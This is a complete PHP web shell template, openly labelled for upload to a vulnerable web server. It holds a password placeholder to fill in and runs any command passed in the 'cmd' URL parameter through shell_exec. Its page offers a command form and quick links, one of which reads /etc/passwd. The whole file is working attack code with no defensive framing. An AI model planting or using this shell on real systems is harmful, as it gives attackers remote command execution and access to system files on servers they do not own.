<?php
/**
 * Simple Web Shell Template
 * Upload this to a vulnerable web server
 *
 * FILL IN THE FOLLOWING PLACEHOLDERS:
 * {{PASSWORD}} - Set a password to protect the shell
 *
 * Usage: http://target.com/shell.php?cmd=ls -la
 */

// Configuration
$password = "{{PASSWORD}}";  // Set your password here
$use_password = true;        // Set to false to disable password protection

// Check password if enabled
if ($use_password) {
    if (!isset($_GET['pass']) || $_GET['pass'] !== $password) {
        http_response_code(403);
        die("Access Denied");
    }
}

// Check if command parameter exists
if (isset($_GET['cmd'])) {
    $cmd = $_GET['cmd'];

    echo "<pre>";
    echo "Command: " . htmlspecialchars($cmd) . "\n";
    echo "Working Directory: " . getcwd() . "\n";
    echo "User: " . get_current_user() . "\n";
    echo str_repeat("-", 80) . "\n\n";

    // Execute command
    $output = shell_exec($cmd . " 2>&1");
    echo htmlspecialchars($output);
    echo "</pre>";
} else {
    ?>
    <!DOCTYPE html>
    <html>
    <head>
        <title>Web Shell</title>
        <style>
            body { font-family: monospace; background: #1e1e1e; color: #d4d4d4; padding: 20px; }
            input[type="text"] { width: 600px; padding: 10px; background: #2d2d2d; color: #d4d4d4; border: 1px solid #3e3e3e; }
            input[type="submit"] { padding: 10px 20px; background: #007acc; color: white; border: none; cursor: pointer; }
            pre { background: #2d2d2d; padding: 15px; border: 1px solid #3e3e3e; }
        </style>
    </head>
    <body>
        <h2>Web Shell</h2>
        <form method="GET">
            <?php if ($use_password): ?>
            <input type="password" name="pass" placeholder="Password" required><br><br>
            <?php endif; ?>
            <input type="text" name="cmd" placeholder="Enter command (e.g., ls -la, whoami, pwd)" autofocus>
            <input type="submit" value="Execute">
        </form>

        <h3>Quick Commands:</h3>
        <ul>
            <li><a href="?cmd=pwd<?php echo $use_password ? '&pass='.$password : ''; ?>">pwd</a> - Current directory</li>
            <li><a href="?cmd=whoami<?php echo $use_password ? '&pass='.$password : ''; ?>">whoami</a> - Current user</li>
            <li><a href="?cmd=ls -la<?php echo $use_password ? '&pass='.$password : ''; ?>">ls -la</a> - List files</li>
            <li><a href="?cmd=uname -a<?php echo $use_password ? '&pass='.$password : ''; ?>">uname -a</a> - System info</li>
            <li><a href="?cmd=cat /etc/passwd<?php echo $use_password ? '&pass='.$password : ''; ?>">cat /etc/passwd</a> - View passwd file</li>
        </ul>
    </body>
    </html>
    <?php
}
?>
